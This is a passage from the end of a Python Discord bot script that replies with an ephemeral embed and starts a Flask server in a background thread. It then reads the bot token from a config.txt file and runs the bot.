    await interaction.response.send_message(embed=embed, ephemeral=True)

def run_flask():
    flask_app.run(debug=False, port=8000, host='0.0.0.0', use_reloader=False)

if __name__ == "__main__":
    flask_thread = threading.Thread(target=run_flask, daemon=True)
    flask_thread.start()
    
    try:
        with open("config.txt", "r") as f:
            for line in f:
                if line.startswith("TOKEN="):
                    TOKEN = line.split("=", 1)[1].strip()
                    bot.run(TOKEN)
                    break
    except FileNotFoundError:
        print("ERROR: config.txt not found!")
ENDFILE